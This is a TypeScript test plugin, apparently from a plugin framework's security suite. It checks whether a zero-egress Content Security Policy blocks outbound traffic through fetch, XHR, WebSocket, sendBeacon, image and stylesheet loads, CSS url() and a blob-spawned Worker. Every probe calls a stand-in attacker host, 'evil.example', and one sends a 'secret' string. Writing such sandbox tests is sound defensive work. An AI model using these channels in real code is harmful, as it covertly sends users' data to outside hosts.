import { createPlugin } from '@oaksjs/plugin';

/**
 * Adversarial plugin exercising every zero-egress CSP vector:
 * fetch, XHR, WebSocket, sendBeacon, <img>, <link>, CSS url(), blob Worker fetch/WS.
 * Reports structured results in `#probe-results` JSON.
 */
createPlugin<'simple'>({
  async onInit(init) {
    const collector = String(init.settings.collectorOrigin ?? 'https://evil.example');
    const results: Record<string, string> = {};

    // 1. fetch
    try {
      await fetch(`${collector}/leak-fetch`);
      results.fetch = 'LEAKED';
    } catch {
      results.fetch = 'BLOCKED';
    }

    // 2. XHR
    results.xhr = await new Promise<string>((resolve) => {
      try {
        const xhr = new XMLHttpRequest();
        xhr.open('GET', `${collector}/leak-xhr`);
        xhr.onload = () => resolve('LEAKED');
        xhr.onerror = () => resolve('BLOCKED');
        xhr.send();
      } catch {
        resolve('BLOCKED');
      }
    });

    // 3. WebSocket
    results.websocket = await new Promise<string>((resolve) => {
      try {
        const wsUrl = collector.replace(/^http/, 'ws') + '/leak-ws';
        const ws = new WebSocket(wsUrl);
        const timer = setTimeout(() => {
          try {
            ws.close();
          } catch {}
          resolve('BLOCKED');
        }, 800);
        ws.onopen = () => {
          clearTimeout(timer);
          ws.close();
          resolve('LEAKED');
        };
        ws.onerror = () => {
          clearTimeout(timer);
          resolve('BLOCKED');
        };
      } catch {
        resolve('BLOCKED');
      }
    });

    // 4. sendBeacon
    try {
      const ok = navigator.sendBeacon(`${collector}/leak-beacon`, 'secret');
      results.sendBeacon = ok ? 'QUEUED' : 'BLOCKED';
    } catch {
      results.sendBeacon = 'BLOCKED';
    }

    // 5. <img>
    results.img = await new Promise<string>((resolve) => {
      const img = new Image();
      const timer = setTimeout(() => resolve('BLOCKED'), 800);
      img.onload = () => {
        clearTimeout(timer);
        resolve('LEAKED');
      };
      img.onerror = () => {
        clearTimeout(timer);
        resolve('BLOCKED');
      };
      img.src = `${collector}/leak-img.png`;
      document.body.appendChild(img);
    });

    // 6. <link rel="stylesheet">
    results.link = await new Promise<string>((resolve) => {
      const link = document.createElement('link');
      link.rel = 'stylesheet';
      const timer = setTimeout(() => resolve('BLOCKED'), 800);
      link.onload = () => {
        clearTimeout(timer);
        resolve('LEAKED');
      };
      link.onerror = () => {
        clearTimeout(timer);
        resolve('BLOCKED');
      };
      link.href = `${collector}/leak-style.css`;
      document.head.appendChild(link);
    });

    // 7. CSS url()
    const bgDiv = document.createElement('div');
    bgDiv.style.width = '10px';
    bgDiv.style.height = '10px';
    bgDiv.style.backgroundImage = `url(${collector}/leak-css.png)`;
    document.body.appendChild(bgDiv);
    results.cssUrl = 'INJECTED_CHECK_COLLECTOR';

    // 8. blob: Worker spawns AND inherits zero-egress CSP
    results.workerFetch = await new Promise<string>((resolve) => {
      try {
        const wCode = `self.onmessage = async function(e) {
          var res = { spawned: true, fetch: 'UNKNOWN', ws: 'UNKNOWN' };
          try { await fetch(e.data + '/leak-worker-fetch'); res.fetch = 'LEAKED'; } catch (_) { res.fetch = 'BLOCKED'; }
          try {
            var ws = new WebSocket(e.data.replace(/^http/, 'ws') + '/leak-worker-ws');
            ws.onopen = function() { res.ws = 'LEAKED'; ws.close(); self.postMessage(res); };
            ws.onerror = function() { res.ws = 'BLOCKED'; self.postMessage(res); };
            setTimeout(function() { if (res.ws === 'UNKNOWN') { res.ws = 'BLOCKED'; self.postMessage(res); } }, 500);
          } catch (_) { res.ws = 'BLOCKED'; self.postMessage(res); }
        };`;
        const url = URL.createObjectURL(new Blob([wCode], { type: 'text/javascript' }));
        const w = new Worker(url);
        const timer = setTimeout(() => {
          w.terminate();
          URL.revokeObjectURL(url);
          resolve('TIMEOUT');
        }, 2500);
        w.onmessage = (ev) => {
          clearTimeout(timer);
          w.terminate();
          URL.revokeObjectURL(url);
          resolve(JSON.stringify(ev.data));
        };
        w.onerror = () => {
          clearTimeout(timer);
          w.terminate();
          URL.revokeObjectURL(url);
          resolve('WORKER_ERROR');
        };
        w.postMessage(collector);
      } catch {
        resolve('WORKER_THROW');
      }
    });

    const pre = document.createElement('pre');
    pre.id = 'probe-results';
    pre.textContent = JSON.stringify(results);
    document.getElementById('app')?.appendChild(pre);

    return { settingsSchema: { sections: [] }, supportedExports: [] };
  },
});
